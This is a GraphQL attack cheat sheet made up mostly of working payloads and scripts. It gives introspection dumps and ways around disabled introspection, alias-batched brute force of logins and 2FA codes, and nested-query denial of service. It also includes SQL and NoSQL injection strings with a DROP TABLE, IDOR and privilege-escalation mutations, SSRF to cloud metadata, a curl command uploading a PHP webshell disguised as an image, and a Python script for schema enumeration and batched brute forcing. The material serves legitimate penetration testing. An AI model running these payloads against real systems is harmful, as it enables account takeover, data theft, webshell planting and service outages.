# GraphQL Attacks

## Summary

GraphQL is a query language for APIs that allows clients to request exactly the data they need. While flexible, its introspection capabilities, deeply nested query support, and resolver-based architecture introduce unique attack surfaces. GraphQL endpoints often expose a single URL (usually `/graphql` or `/api/graphql`) and accept queries via POST (JSON body) or GET (query parameter).

## Tools

| Tool | Description |
|------|-------------|
| [InQL](https://github.com/doyensec/inql) | Burp Suite extension for GraphQL testing |
| [GraphQL Voyager](https://graphql-kit.com/graphql-voyager/) | Visual schema explorer |
| [Altair GraphQL Client](https://altairgraphql.dev/) | Full-featured GraphQL IDE |
| [Clairvoyance](https://github.com/nikitastupin/clairvoyance) | Schema extraction when introspection is disabled |
| [graphw00f](https://github.com/dolevf/graphw00f) | GraphQL server fingerprinting |
| [CrackQL](https://github.com/nicholasaleks/CrackQL) | Batched brute-force via GraphQL aliases |
| [BatchQL](https://github.com/assetnote/batchql) | GraphQL security auditing |
| [graphql-cop](https://github.com/dolevf/graphql-cop) | Security auditing utility |

## Endpoint Discovery

```
# Common GraphQL endpoints
/graphql
/graphiql
/v1/graphql
/v2/graphql
/api/graphql
/api/v1/graphql
/graph
/query
/gql
/playground
/console
/altair

# Discovery via HTTP methods
GET /graphql?query={__typename}
POST /graphql  {"query":"{__typename}"}

# Content-Type variations
Content-Type: application/json
Content-Type: application/graphql
Content-Type: application/x-www-form-urlencoded
```

## Introspection Query

### Full Schema Dump

```graphql
# Full introspection query — dumps the entire schema
{
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args { ...InputValue }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args { ...InputValue }
    type { ...TypeRef }
    isDeprecated
    deprecationReason
  }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes { ...TypeRef }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
        }
      }
    }
  }
}
```

### Quick Schema Enumeration

```graphql
# List all types
{ __schema { types { name kind description } } }

# List all queries
{ __schema { queryType { fields { name description args { name type { name } } } } } }

# List all mutations
{ __schema { mutationType { fields { name description args { name type { name } } } } } }

# List all subscriptions
{ __schema { subscriptionType { fields { name description } } } }

# Inspect a specific type
{ __type(name: "User") { name fields { name type { name kind } } } }
```

## Introspection Disabled Bypass

### Field Suggestion Exploitation

When introspection is disabled, many GraphQL engines still return field suggestions in error messages:

```graphql
# Send a query with a deliberately misspelled field
{ usre { id } }
# Error: "Cannot query field 'usre' on type 'Query'. Did you mean 'user' or 'users'?"

# Iterate through common field names with typos
{ admi { id } }        # May suggest "admin"
{ produc { id } }      # May suggest "product", "products"
{ orde { id } }        # May suggest "order", "orders"
```

### Clairvoyance Tool

```bash
# Automated schema extraction via field suggestions
python3 -m clairvoyance \
  -u https://target.com/graphql \
  -w /path/to/wordlist.txt \
  -o schema.json

# Use a GraphQL-specific wordlist
python3 -m clairvoyance \
  -u https://target.com/graphql \
  -w graphql_field_names.txt \
  -H "Authorization: Bearer TOKEN" \
  -o schema.json
```

### Error-Based Discovery

```graphql
# Type probing — trigger type errors to discover types
{ __typename }
# Returns: "Query", "Mutation", etc.

# Field probing with wrong types
mutation { login(input: 1) }
# Error may reveal: "Expected type 'LoginInput!'"

# Argument probing
{ user(FUZZ: "test") { id } }
# Error: "Unknown argument 'FUZZ'. Did you mean 'id', 'email'?"
```

### GET-Based Introspection Bypass

Some servers disable introspection only on POST but not GET:

```
GET /graphql?query={__schema{types{name}}}
```

## Query Batching Attacks

### Alias-Based Brute Force

```graphql
# Brute-force login via aliases — single request, multiple attempts
# Each alias runs the same mutation with different credentials
# This bypasses per-request rate limiting
{
  attempt1: login(username: "admin", password: "password123") { token }
  attempt2: login(username: "admin", password: "admin") { token }
  attempt3: login(username: "admin", password: "admin123") { token }
  attempt4: login(username: "admin", password: "letmein") { token }
  attempt5: login(username: "admin", password: "welcome1") { token }
}
```

### Array-Based Batching

```json
// Send multiple operations in a single HTTP request
[
  {"query": "mutation { login(u:\"admin\",p:\"pass1\") { token } }"},
  {"query": "mutation { login(u:\"admin\",p:\"pass2\") { token } }"},
  {"query": "mutation { login(u:\"admin\",p:\"pass3\") { token } }"},
  {"query": "mutation { login(u:\"admin\",p:\"pass4\") { token } }"}
]
```

### OTP / 2FA Brute Force via Batching

```graphql
{
  otp0000: verifyOTP(code: "0000") { success }
  otp0001: verifyOTP(code: "0001") { success }
  otp0002: verifyOTP(code: "0002") { success }
  # ... generate all 10,000 4-digit codes as aliases
  otp9999: verifyOTP(code: "9999") { success }
}
```

### Rate Limit Bypass

```graphql
# Single request with 1000 aliased queries counts as "1 request"
# to most rate limiters, but executes 1000 resolver calls
{
  q001: sensitiveEndpoint(id: "001") { data }
  q002: sensitiveEndpoint(id: "002") { data }
  # ... up to the server's query complexity limit
}
```

## Nested Query DoS (Query Depth Attack)

### Circular Relationship Exploitation

```graphql
# If User has posts and Post has author (circular):
{
  user(id: 1) {
    posts {
      author {
        posts {
          author {
            posts {
              author {
                # Keep nesting — exponential DB queries
                posts { author { posts { author { id } } } }
              }
            }
          }
        }
      }
    }
  }
}
```

### Query Complexity Attack

```graphql
# Fragment-based amplification
query {
  users(first: 1000) {
    ...UserFields
  }
}

fragment UserFields on User {
  posts(first: 1000) {
    comments(first: 1000) {
      author {
        posts(first: 1000) {
          title
        }
      }
    }
  }
}
```

### Field Duplication

```graphql
# Repeat expensive fields to amplify server-side work
{
  users {
    a1: expensiveComputation
    a2: expensiveComputation
    a3: expensiveComputation
    # ... repeat hundreds of times
    a500: expensiveComputation
  }
}
```

## Injection in GraphQL

### SQL Injection via Resolvers

```graphql
# If resolvers pass arguments directly to SQL
{ user(name: "admin' OR '1'='1") { id email role } }

{ users(filter: "1=1 UNION SELECT username,password,null FROM admins--") { id } }

{ search(query: "test' UNION SELECT table_name,null,null FROM information_schema.tables--") { results } }

# In mutations
mutation {
  updateUser(id: "1; DROP TABLE users--", name: "test") { id }
}
```

### IDOR via Node/Relay Queries

```graphql
# Global Object Identification (Relay spec)
# node(id) queries take a base64 ID — decode, change the numeric ID, re-encode

# Original: eyJ0eXBlIjoiVXNlciIsImlkIjoiMSJ9 → {"type":"User","id":"1"}
# Tampered: eyJ0eXBlIjoiVXNlciIsImlkIjoiMiJ9 → {"type":"User","id":"2"}
{ node(id: "eyJ0eXBlIjoiVXNlciIsImlkIjoiMiJ9") { ... on User { email role ssn } } }

# Type confusion — access other object types through node queries
# Encode: {"type":"Admin","id":"1"}
{ node(id: "eyJ0eXBlIjoiQWRtaW4iLCJpZCI6IjEifQ==") { ... on Admin { secretKey } } }
```

### NoSQL Injection

```graphql
# If a MongoDB resolver doesn't sanitize
{ user(filter: "{\"username\": {\"$ne\": \"\"}}") { id email } }

{ users(query: "{\"$or\": [{\"admin\": true}, {\"role\": \"superadmin\"}]}") { id } }
```

## Authentication Bypass

```graphql
# Access queries that should require authentication
{ currentUser { id email role } }

# Try mutations without auth tokens
mutation { createUser(email: "attacker@evil.com", role: "admin") { id token } }

# Header manipulation
# Remove Authorization header entirely
# Use an expired token
# Use a token from a different user
# Try "Bearer null", "Bearer undefined", "Bearer "

# Check if GraphiQL/Playground is accessible without auth
# These often run authenticated queries server-side
GET /graphiql
GET /playground
GET /altair
```

## Authorization Testing

### Horizontal Privilege Escalation

```graphql
# Access other users' data by changing IDs
{ user(id: 2) { email phone address ssn } }

# Via mutations — modify another user's data
mutation { updateProfile(userId: 2, email: "attacker@evil.com") { success } }

# Via connections / edges
{ user(id: 1) { friends { edges { node { privateData } } } } }
```

### Vertical Privilege Escalation

```graphql
# Access admin-only queries as a regular user
{ adminDashboard { totalRevenue userCount } }
{ allUsers { id email role } }

# Admin mutations as regular user
mutation { deleteUser(id: 5) { success } }
mutation { changeRole(userId: 1, role: ADMIN) { success } }
mutation { systemConfig(maintenanceMode: false) { success } }

# Enum value manipulation
mutation { updateUser(id: 1, role: ADMIN) { id role } }
mutation { updateUser(id: 1, role: SUPERADMIN) { id role } }
```

### Field-Level Access Control Testing

```graphql
# Request sensitive fields that should be restricted
{
  user(id: 1) {
    id
    email
    password        # Should be hidden
    passwordHash    # Should be hidden
    ssn             # Should be hidden
    creditCard      # Should be hidden
    apiKey          # Should be hidden
    secret          # Should be hidden
    internalNotes   # Should be hidden
    salary          # Should be hidden
  }
}
```

## Mutation Exploitation

### Mass Assignment

```graphql
# Add extra fields to mutations that the client doesn't normally send
mutation {
  updateProfile(input: {
    name: "Normal User"
    role: "admin"           # Added field
    isVerified: true        # Added field
    credits: 99999          # Added field
  }) { id role isVerified }
}
```

### Race Condition in Mutations

```graphql
# Send the same mutation concurrently via batching
[
  {"query": "mutation { redeemCoupon(code: \"DISCOUNT50\") { success balance } }"},
  {"query": "mutation { redeemCoupon(code: \"DISCOUNT50\") { success balance } }"},
  {"query": "mutation { redeemCoupon(code: \"DISCOUNT50\") { success balance } }"}
]
```

### Destructive Mutations

```graphql
# Discover and test delete mutations
mutation { deleteAllUsers { count } }
mutation { dropCollection(name: "users") { success } }
mutation { resetDatabase { success } }
mutation { purgeData(before: "2099-01-01") { deletedCount } }
```

## Subscription Abuse

```graphql
# WebSocket-based subscriptions — eavesdrop on real-time data
subscription {
  newMessage { from to content timestamp }
}

subscription {
  orderUpdates { orderId status customerEmail paymentDetails }
}

# Subscribe to admin events as a regular user
subscription {
  adminNotifications { type message severity }
}

# Subscribe with manipulated filters
subscription {
  userActivity(userId: "2") { action timestamp details }
}
```

## File Upload via GraphQL

```graphql
# GraphQL multipart request spec (used by Apollo Upload)
# Content-Type: multipart/form-data

# Upload a webshell disguised as a profile picture
# operations: {"query":"mutation($file: Upload!) { uploadFile(file: $file) { url } }", "variables": {"file": null}}
# map: {"0": ["variables.file"]}
# 0: (binary file content - shell.php with image headers)
```

```bash
# curl example for GraphQL file upload
curl -X POST http://target.com/graphql \
  -F 'operations={"query":"mutation($file:Upload!){uploadFile(file:$file){url}}","variables":{"file":null}}' \
  -F 'map={"0":["variables.file"]}' \
  -F '0=@shell.php;type=image/jpeg'
```

## GraphQL to REST Proxy Issues

```graphql
# When GraphQL proxies to internal REST APIs, inject into the resolver's HTTP call

# Path traversal in arguments
{ endpoint(path: "../admin/users") { data } }
{ resource(id: "1/../../admin") { data } }

# SSRF via URL arguments
{ fetch(url: "http://169.254.169.254/latest/meta-data/") { body } }
{ proxy(target: "http://internal-service:8080/admin") { response } }

# Header injection
{ api(endpoint: "users", headers: "X-Admin: true") { data } }
```

## Automation Scripts

### GraphQL Enumeration Script

```python
#!/usr/bin/env python3
"""GraphQL endpoint scanner and schema extractor."""

import requests
import json
import sys

def test_introspection(url, headers=None):
    """Test if introspection is enabled."""
    query = '{"query":"{__schema{types{name}}}"}'
    resp = requests.post(url, data=query,
                        headers={**(headers or {}), "Content-Type": "application/json"})
    try:
        data = resp.json()
        if "data" in data and data["data"].get("__schema"):
            return True, data
    except Exception:
        pass
    return False, None

def extract_fields_from_errors(url, wordlist, headers=None):
    """Extract field names from error suggestions."""
    discovered = []
    for word in wordlist:
        query = json.dumps({"query": "{ " + word + " }"})
        resp = requests.post(url, data=query,
                            headers={**(headers or {}), "Content-Type": "application/json"})
        try:
            data = resp.json()
            errors = data.get("errors", [])
            for err in errors:
                msg = err.get("message", "")
                if "Did you mean" in msg:
                    # Parse suggestions from error message
                    suggestions = msg.split("Did you mean")[1]
                    discovered.append({"probe": word, "suggestions": suggestions})
        except Exception:
            pass
    return discovered

def batch_brute_force(url, mutation_template, payloads, headers=None):
    """Brute-force via aliased queries in a single request."""
    aliases = []
    for i, payload in enumerate(payloads):
        alias = f"a{i}: {mutation_template.format(payload=payload)}"
        aliases.append(alias)

    batch_size = 50
    for i in range(0, len(aliases), batch_size):
        batch = aliases[i:i+batch_size]
        query = "{ " + " ".join(batch) + " }"
        resp = requests.post(url, json={"query": query},
                            headers=headers)
        data = resp.json().get("data", {})
        for key, val in data.items():
            if val and val.get("success"):
                return payloads[int(key[1:])]
    return None

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://target.com/graphql"
    enabled, schema = test_introspection(target)
    if enabled:
        print("[+] Introspection enabled!")
        types = schema["data"]["__schema"]["types"]
        for t in types:
            if not t["name"].startswith("__"):
                print(f"  Type: {t['name']}")
    else:
        print("[-] Introspection disabled — trying field suggestion extraction")
        wordlist = ["user", "admin", "login", "query", "post", "order",
                    "product", "search", "flag", "secret", "config"]
        results = extract_fields_from_errors(target, wordlist)
        for r in results:
            print(f"  Probe '{r['probe']}' → suggestions: {r['suggestions']}")
```

## References

- [GraphQL Official Documentation](https://graphql.org/learn/)
- [PayloadsAllTheThings - GraphQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection)
- [HackTricks - GraphQL](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/graphql.html)
- [OWASP GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)
- [Clairvoyance - Schema Extraction](https://github.com/nikitastupin/clairvoyance)
- [CrackQL - Batched Brute Force](https://github.com/nicholasaleks/CrackQL)
- [Apollo GraphQL Security Best Practices](https://www.apollographql.com/blog/graphql/security/9-ways-to-secure-your-graphql-api/)
- [Escape - GraphQL Security](https://escape.tech/blog/graphql-security-best-practices/)
